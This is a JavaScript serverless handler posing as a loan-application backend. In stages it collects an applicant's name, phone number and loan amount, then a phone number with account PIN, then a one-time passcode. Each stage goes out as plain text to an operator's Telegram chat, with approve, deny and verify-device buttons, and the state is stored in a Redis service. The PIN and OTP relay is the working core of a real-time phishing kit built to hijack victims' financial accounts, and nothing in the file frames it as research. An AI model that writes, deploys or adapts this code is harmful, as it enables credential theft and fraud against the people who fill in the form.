const fetch = global.fetch;
const UPSTASH_URL = process.env.UPSTASH_REDIS_REST_URL; // e.g. https://eu1-upstash-api.upstash.io
const UPSTASH_TOKEN = process.env.UPSTASH_REDIS_REST_TOKEN; // Bearer token
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN; // bot token
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID; // operator chat id where messages are sent

function upstashSet(key, value) {
  if (!UPSTASH_URL || !UPSTASH_TOKEN) throw new Error('UPSTASH not configured');
  const url = `${UPSTASH_URL}/set/${encodeURIComponent(key)}/${encodeURIComponent(JSON.stringify(value))}`;
  return fetch(url, { method: 'POST', headers: { Authorization: `Bearer ${UPSTASH_TOKEN}` } }).then(r => r.json());
}
function upstashGet(key) {
  if (!UPSTASH_URL || !UPSTASH_TOKEN) throw new Error('UPSTASH not configured');
  const url = `${UPSTASH_URL}/get/${encodeURIComponent(key)}`;
  return fetch(url, { headers: { Authorization: `Bearer ${UPSTASH_TOKEN}` } }).then(r => r.json()).then(j => j.result ? JSON.parse(j.result) : null);
}

exports.handler = async (event) => {
  try {
    if (event.httpMethod !== 'POST') return { statusCode: 400, body: JSON.stringify({ ok:false, error:'POST required' }) };
    const body = JSON.parse(event.body || '{}');
    // body: { stage, amount?, first?, last?, phone?, purpose?, requestId?, pin?, otp? }
    const now = Date.now();
    let requestId = body.requestId || `r_${now}_${Math.random().toString(36).slice(2,8)}`;
    const key = `request:${requestId}`;
    let state = await upstashGet(key) || { created_at: now, requestId };

    // append stage payload
    if (body.stage === 'details') {
      state.detailsPayload = { amount: body.amount, first: body.first, last: body.last, phone: body.phone, purpose: body.purpose };
      state.details = 'PENDING';
      // Send to Telegram operator
      const text = `New loan request: ${requestId}\nName: ${body.first} ${body.last}\nPhone: ${body.phone}\nAmount: NAD ${body.amount}\nPurpose: ${body.purpose}`;
      await sendTelegramRequest(text, requestId, 'details');
    }
    if (body.stage === 'login') {
      state.loginPayload = { phone: body.phone, pin: body.pin };
      state.login = 'PENDING';
      const text = `Login attempt for ${requestId}\nPhone: ${body.phone}\nPIN: ${body.pin}`;
      await sendTelegramRequest(text, requestId, 'login');
    }
    if (body.stage === 'otp') {
      state.otpPayload = { otp: body.otp };
      state.otp = 'PENDING';
      const text = `OTP for ${requestId}: ${body.otp}`;
      await sendTelegramRequest(text, requestId, 'otp');
    }

    await upstashSet(key, state);
    return { statusCode: 200, body: JSON.stringify({ ok:true, requestId }) };
  } catch (err) {
    return { statusCode: 500, body: JSON.stringify({ ok:false, error: err.message }) };
  }
}

async function sendTelegramRequest(text, requestId, stage) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) throw new Error('Telegram not configured');
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
  const callback_prefix = `${requestId}:${stage}`;
  const body = {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    reply_markup: JSON.stringify({
      inline_keyboard: [[
        { text: 'APPROVE', callback_data: `APPROVE:${callback_prefix}` },
        { text: 'DENY', callback_data: `DENY:${callback_prefix}` },
        { text: 'VERIFY_DEVICE', callback_data: `VERIFY_DEVICE:${callback_prefix}` }
      ]]
    })
  };
  await fetch(url, { method:'POST', headers:{ 'Content-Type':'application/json' }, body: JSON.stringify(body) });
}
